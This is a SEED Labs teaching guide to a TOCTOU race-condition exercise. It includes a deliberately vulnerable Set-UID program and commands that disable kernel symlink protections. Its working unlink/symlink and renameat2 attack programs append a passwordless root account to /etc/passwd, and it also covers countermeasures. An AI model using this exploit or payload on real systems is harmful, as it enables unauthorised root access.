# SEED Labs: Race Condition Vulnerability Lab Guide
**Course Reference:** Software Security / Computer & Internet Security (SEED Labs)  
**Lab Document:** [SW_Race_Condition.pdf](file:///c:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/class-contents/lab-contents/SW_Race_Condition.pdf)  
**Target Environment:** SEED Ubuntu 20.04 VM (or equivalent Linux environment)

---

## Table of Contents
1. [Overview & Core Security Theory](#1-overview--core-security-theory)
2. [Environment Setup & Turning Off Countermeasures](#2-environment-setup--turning-off-countermeasures)
3. [The Target Vulnerable Program (`vulp.c`)](#3-the-target-vulnerable-program-vulpc)
4. [Task 1: Choosing Our Target (`/etc/passwd`)](#4-task-1-choosing-our-target-etcpasswd)
5. [Task 2: Launching the Race Condition Attack](#5-task-2-launching-the-race-condition-attack)
   - [Task 2.A: Simulating a Slow Machine](#task-2a-simulating-a-slow-machine)
   - [Task 2.B: The Real Attack (Non-Atomic Unlink/Symlink)](#task-2b-the-real-attack-non-atomic-unlinksymlink)
   - [Task 2.C: An Improved Attack Method (Atomic Swap with `renameat2`)](#task-2c-an-improved-attack-method-atomic-swap-with-renameat2)
6. [Task 3: Countermeasures](#6-task-3-countermeasures)
   - [Task 3.A: Applying the Principle of Least Privilege](#task-3a-applying-the-principle-of-least-privilege)
   - [Task 3.B: Using Ubuntu's Built-in Protection Scheme](#task-3b-using-ubuntus-built-in-protection-scheme)
7. [Lab Report Summary & Question Answers](#7-lab-report-summary--question-answers)

---

## 1. Overview & Core Security Theory

### What is a Race Condition?
A **race condition** occurs when multiple concurrently running processes or threads access and manipulate shared resources (such as files, memory, or network sockets), and the final outcome of the execution depends strictly on the timing or scheduling order in which the operations occur.

If a privileged program (such as a root-owned `Set-UID` binary) suffers from a race condition, an unprivileged user can run an exploit program concurrently to "race" against it, altering the resource state at a critical moment to force the privileged program to perform unintended actions.

### The TOCTOU Flaw (Time-of-Check to Time-of-Use)
In Unix-like systems, operations on file systems are often split into distinct system calls:
1. **Time of Check (TOC):** The program checks if an operation is permitted (e.g., using `access()`).
2. **Time of Use (TOU):** The program actually accesses the file (e.g., using `fopen()` or `open()`).

```
Process A (Set-UID root):   [ access("/tmp/XYZ") ] -------- WINDOW --------> [ fopen("/tmp/XYZ") ]
                                    │                                                 │
                               Check passes                                      Opens file
                                    │                                                 │
Process B (Attacker):               └──> [ Swaps /tmp/XYZ -> /etc/passwd ] ───────────┘
```

Because `access()` and `fopen()` are **not atomic**, a time window exists between the two calls. If an attacker changes the file entity bound to the path `/tmp/XYZ` during this window, the check was evaluated on the original file, but the write takes place on the target system file.

### Real UID vs. Effective UID in Set-UID Programs
* **Real UID (RUID):** Identifies who launched the process (e.g., the regular user `seed`, UID 1000).
* **Effective UID (EUID):** Determines the process's access permissions. When a Set-UID root binary runs, its EUID is `0` (`root`), giving it root-level write permissions across the filesystem.
* **The Flaw of `access()`:** The `access()` system call deliberately checks permissions against the **Real UID** (`RUID`). However, when `fopen()` subsequently executes, the kernel evaluates permissions against the **Effective UID** (`EUID = 0`). The programmer assumed that checking with `access()` made `fopen()` safe, creating the TOCTOU window.

---

## 2. Environment Setup & Turning Off Countermeasures

Modern Linux kernels (Ubuntu 10.10 and later) include kernel-level protections against symlink attacks in sticky, world-writable directories such as `/tmp`. We must temporarily disable these protections to observe the vulnerability.

### Step 1: Backup `/etc/passwd`
> [!IMPORTANT]
> If a race condition error corrupts `/etc/passwd`, you will lose account access on the VM. Always take a backup first:

```bash
sudo cp /etc/passwd /etc/passwd.bak
```

### Step 2: Disable Kernel Symlink & Regular Protections
Run the following commands in the terminal:

```bash
# Ubuntu 20.04 (SEED VM default)
sudo sysctl -w fs.protected_symlinks=0
sudo sysctl -w fs.protected_regular=0
```

*(Note for other Ubuntu versions: On Ubuntu 16.04 use `sudo sysctl -w fs.protected_symlinks=0`; on Ubuntu 12.04 use `sudo sysctl -w kernel.yama.protected_sticky_symlinks=0`).*

Verify that the countermeasures are disabled:
```bash
sysctl fs.protected_symlinks fs.protected_regular
```
Expected output:
```text
fs.protected_symlinks = 0
fs.protected_regular = 0
```

---

## 3. The Target Vulnerable Program (`vulp.c`)

### Source Code: `vulp.c`
Create `vulp.c` in your working directory:

```c
/* vulp.c */
#include <stdio.h>
#include <unistd.h>
#include <string.h>

int main()
{
    char * fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;

    /* Get user input from standard input */
    scanf("%50s", buffer);

    if (!access(fn, W_OK)) {               /* [CHECK] Evaluated with Real UID (seed) */
        fp = fopen(fn, "a+");            /* [USE]   Evaluated with Effective UID (root) */
        fwrite("\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    }
    else {
        printf("No permission \n");
    }

    return 0;
}
```

### Compilation & Set-UID Permissions
Compile `vulp.c`, assign ownership to `root`, and set the Set-UID bit (`chmod 4755`):

```bash
gcc vulp.c -o vulp
sudo chown root vulp
sudo chmod 4755 vulp
```

Verify permissions:
```bash
ls -l vulp
```
Expected output:
```text
-rwsr-xr-x 1 root root ... vulp
```
*(Notice the `s` in `-rwsr-xr-x`, confirming root Set-UID execution).*

---

## 4. Task 1: Choosing Our Target (`/etc/passwd`)

### Understanding `/etc/passwd` Structure
In Unix/Linux, user accounts are recorded in `/etc/passwd`. Each record contains 7 colon-separated fields:
```text
username:password:UID:GID:gecos:home_directory:shell
```
Example (`root`):
```text
root:x:0:0:root:/root:/bin/bash
```

Key observations:
1. **User ID (UID) = 0:** Privilege is granted by having `UID = 0`, regardless of the account name. Any user with UID `0` has root privileges.
2. **Password Field (`x` vs. Hash):** An `x` tells the OS to check `/etc/shadow`. However, if a valid password hash is entered directly into `/etc/passwd`, Linux will authenticate directly against it without checking `/etc/shadow`.

### The Magic Hash (`U6aMy0wojraho`)
Ubuntu Live CD historical hash `U6aMy0wojraho` corresponds to an empty password (just pressing Enter).

Our crafted root user payload:
```text
test:U6aMy0wojraho:0:0:test:/root:/bin/bash
```

### Manual Verification
1. As superuser, manually append this line to verify the hash behavior:
   ```bash
   sudo bash -c 'echo "test:U6aMy0wojraho:0:0:test:/root:/bin/bash" >> /etc/passwd'
   ```
2. Switch user to `test`:
   ```bash
   su test
   ```
   When prompted for password, hit **Enter**.
3. Verify privileges:
   ```bash
   id
   # Output: uid=0(root) gid=0(root) groups=0(root)
   exit
   ```
4. **Clean up before proceeding with attack tasks:**
   ```bash
   sudo cp /etc/passwd.bak /etc/passwd
   ```

---

## 5. Task 2: Launching the Race Condition Attack

---

### Task 2.A: Simulating a Slow Machine

To understand the attack window, we artificially enlarge the gap between `access()` and `fopen()` using `sleep(10)`.

#### 1. Modify `vulp.c`
```c
/* vulp_sleep.c */
#include <stdio.h>
#include <unistd.h>
#include <string.h>

int main()
{
    char * fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;

    scanf("%50s", buffer);

    if (!access(fn, W_OK)) {
        /* ARTIFICIAL SLOWDOWN: 10 second window */
        sleep(10);

        fp = fopen(fn, "a+");
        fwrite("\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    }
    else {
        printf("No permission \n");
    }

    return 0;
}
```

Compile and set Set-UID:
```bash
gcc vulp_sleep.c -o vulp_sleep
sudo chown root vulp_sleep
sudo chmod 4755 vulp_sleep
```

#### 2. Manual Exploitation Steps
1. **Initialize harmless file owned by `seed`:**
   ```bash
   rm -f /tmp/XYZ
   touch /tmp/XYZ
   ```
2. **Terminal 1: Execute `vulp_sleep`:**
   ```bash
   ./vulp_sleep
   ```
   Type the input payload:
   ```text
   test:U6aMy0wojraho:0:0:test:/root:/bin/bash
   ```
   Hit Enter. The program now enters `sleep(10)`.

3. **Terminal 2 (Within the 10-second sleep):**
   Quickly replace `/tmp/XYZ` with a symlink to `/etc/passwd`:
   ```bash
   ln -sf /etc/passwd /tmp/XYZ
   ```

4. **Verify Result:**
   Once `vulp_sleep` finishes in Terminal 1, check `/etc/passwd`:
   ```bash
   tail -n 2 /etc/passwd
   ```
   The payload entry is successfully appended.
5. **Clean up:**
   ```bash
   sudo cp /etc/passwd.bak /etc/passwd
   rm -f /tmp/XYZ
   ```

---

### Task 2.B: The Real Attack (Non-Atomic Unlink/Symlink)

In production systems, there is no `sleep()`. The time window between `access()` and `fopen()` is measured in microseconds. The attack must run in a continuous loop in parallel with the victim process.

#### 1. Attacker Program (`attack_basic.c`)
```c
/* attack_basic.c */
#include <unistd.h>

int main()
{
    while (1) {
        unlink("/tmp/XYZ");
        symlink("/dev/null", "/tmp/XYZ");
        usleep(100);

        unlink("/tmp/XYZ");
        symlink("/etc/passwd", "/tmp/XYZ");
        usleep(100);
    }
    return 0;
}
```
Compile:
```bash
gcc attack_basic.c -o attack_basic
```

#### 2. Victim Automation Loop (`target_run.sh`)
```bash
#!/bin/bash
# target_run.sh

PAYLOAD="test:U6aMy0wojraho:0:0:test:/root:/bin/bash"
CHECK_FILE="ls -l /etc/passwd"
OLD=$($CHECK_FILE)
NEW=$($CHECK_FILE)

echo "Starting attack verification loop..."

while [ "$OLD" = "$NEW" ]
do
    echo "$PAYLOAD" | ./vulp
    NEW=$($CHECK_FILE)
done

echo "SUCCESS: The /etc/passwd file has been modified!"
```
Make executable:
```bash
chmod +x target_run.sh
```

#### 3. Execution & The "Sticky Bit" Trap
1. In Terminal 1: Run `./attack_basic`
2. In Terminal 2: Run `./target_run.sh`

**Observation in Task 2.B:**
Often, after running for some time, the attack stalls and `./target_run.sh` prints:
```text
No permission
No permission
...
```
Checking `/tmp/XYZ`:
```bash
ls -l /tmp/XYZ
# Output: -rw-r--r-- 1 root root ... /tmp/XYZ
```
*Why this happens:*
Because `/tmp` has the sticky bit (`t`), only the owner of a file can remove/unlink it. If `vulp` runs `fopen()` at the exact moment right after `unlink("/tmp/XYZ")` occurs, `vulp` (running as root) creates a new regular file `/tmp/XYZ` owned by **root**. After that, `attack_basic` (running as unprivileged user `seed`) cannot delete or replace it, permanently deadlocking the attack.

To temporarily bypass this in Task 2.B, root must intervene:
```bash
sudo rm -f /tmp/XYZ
```

---

### Task 2.C: An Improved Attack Method (Atomic Swap with `renameat2`)

To eliminate the deadlock where root takes ownership of `/tmp/XYZ`, the attacker program must never leave `/tmp/XYZ` in a deleted state. The swap between the harmless file and `/etc/passwd` must be **atomic**.

Linux provides the `renameat2()` system call with the flag `RENAME_EXCHANGE` to atomically exchange two paths in filesystem metadata.

#### Improved Attacker Program (`attack_atomic.c`)
```c
/* attack_atomic.c */
#define _GNU_SOURCE
#include <stdio.h>
#include <unistd.h>
#include <fcntl.h>
#include <linux/fs.h>

int main()
{
    unsigned int flags = RENAME_EXCHANGE;

    /* Initialize two symlinks owned by seed */
    unlink("/tmp/XYZ");
    symlink("/dev/null", "/tmp/XYZ");

    unlink("/tmp/ABC");
    symlink("/etc/passwd", "/tmp/ABC");

    while (1) {
        /* Atomically exchange /tmp/XYZ and /tmp/ABC */
        renameat2(0, "/tmp/XYZ", 0, "/tmp/ABC", flags);
        usleep(50);
    }

    return 0;
}
```

Compile:
```bash
gcc attack_atomic.c -o attack_atomic
```

#### Step-by-Step Execution:
1. Ensure `/tmp/XYZ` and `/tmp/ABC` are clean:
   ```bash
   rm -f /tmp/XYZ /tmp/ABC
   sudo cp /etc/passwd.bak /etc/passwd
   ```
2. Terminal 1: Run atomic attack:
   ```bash
   ./attack_atomic
   ```
3. Terminal 2: Run target loop:
   ```bash
   ./target_run.sh
   ```
4. Within seconds (usually under 1 minute), `./target_run.sh` stops:
   ```text
   SUCCESS: The /etc/passwd file has been modified!
   ```
5. Terminate `./attack_atomic` with `Ctrl+C`.
6. Verify root login:
   ```bash
   su test
   # Press Enter
   whoami
   # Output: root
   exit
   ```

---

## 6. Task 3: Countermeasures

---

### Task 3.A: Applying the Principle of Least Privilege

The root cause of the vulnerability is that the program uses root privileges for operations that only require normal user permissions.

By applying the **Principle of Least Privilege**, the program temporarily drops its effective root privilege to the real user ID (`seed`) using `seteuid()`.

#### Fixed Source Code: `vulp_fixed.c`
```c
/* vulp_fixed.c */
#include <stdio.h>
#include <unistd.h>
#include <string.h>

int main()
{
    char * fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;

    uid_t real_uid = getuid();

    scanf("%50s", buffer);

    /* Temporarily drop root privileges */
    seteuid(real_uid);

    /* fopen now executes with seed permissions (EUID = real_uid) */
    fp = fopen(fn, "a+");
    if (fp != NULL) {
        fwrite("\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    } else {
        printf("No permission \n");
    }

    /* Restore root privilege if needed for other privileged tasks */
    /* seteuid(0); */

    return 0;
}
```

#### Verification:
1. Compile and set Set-UID:
   ```bash
   gcc vulp_fixed.c -o vulp_fixed
   sudo chown root vulp_fixed
   sudo chmod 4755 vulp_fixed
   ```
2. Run `./attack_atomic` in Terminal 1.
3. Update `target_run.sh` to call `./vulp_fixed` and run it in Terminal 2.
4. **Observation:** The attack loop runs indefinitely without modifying `/etc/passwd`. Every time `/tmp/XYZ` points to `/etc/passwd`, `fopen()` fails with `Permission denied` because `seed` does not have write access to `/etc/passwd`.

---

### Task 3.B: Using Ubuntu's Built-in Protection Scheme

Restore the kernel's built-in symlink protection:
```bash
sudo sysctl -w fs.protected_symlinks=1
```

#### Testing:
1. Run original vulnerable binary `./vulp` in parallel with `./attack_atomic`.
2. **Observation:** The attack immediately fails. The kernel prevents `vulp` from following the `/tmp/XYZ` symlink to `/etc/passwd`.

#### How it works:
Under `fs.protected_symlinks = 1`, the Linux kernel restricts dereferencing symbolic links in world-writable sticky directories (e.g., `/tmp`). A symlink will only be followed if:
1. The follower owns the symlink, OR
2. The owner of the sticky directory owns the symlink.

Since `vulp` runs with EUID `0` (root), but the symlink is owned by `seed` (UID 1000), condition 1 fails. Since `/tmp` is owned by root, condition 2 fails if the symlink is owned by `seed`. Thus, the kernel blocks the dereference and returns `-EACCES`.

#### Limitations of `fs.protected_symlinks`:
1. **Scope restricted to sticky directories:** It only protects directories with the sticky bit set (like `/tmp`). It provides no protection if vulnerable files are located in standard directories (e.g., `/var/tmp/custom`, user home directories, or shared app directories).
2. **Does not eliminate code-level TOCTOU:** Programs remain vulnerable to hard link attacks or non-symlink race conditions unless code-level atomic operations (`open(..., O_CREAT | O_EXCL)`) or privilege dropping (`seteuid()`) are applied.

---

## 7. Lab Report Summary & Question Answers

| Section | Core Concept Demonstrated | Key Observation / Finding |
| :--- | :--- | :--- |
| **Task 1** | Target selection in `/etc/passwd` | Password field hash bypasses `/etc/shadow`. UID 0 provides complete root access. |
| **Task 2.A** | TOCTOU timing window | Manual symlink redirection during `sleep(10)` successfully redirects privileged writes. |
| **Task 2.B** | Non-atomic race attack (`unlink` / `symlink`) | Attack suffers from a race condition itself; root ownership of `/tmp/XYZ` causes deadlock. |
| **Task 2.C** | Atomic swap attack (`renameat2`) | Eliminates window of missing file; reliably redirects `vulp` into `/etc/passwd` within minutes. |
| **Task 3.A** | Principle of Least Privilege | `seteuid(getuid())` ensures file writes occur under caller privileges, neutralizing TOCTOU. |
| **Task 3.B** | Kernel sticky symlink protection | Kernel enforces follower ownership checks on symlinks in `/tmp`, stopping traversal. |
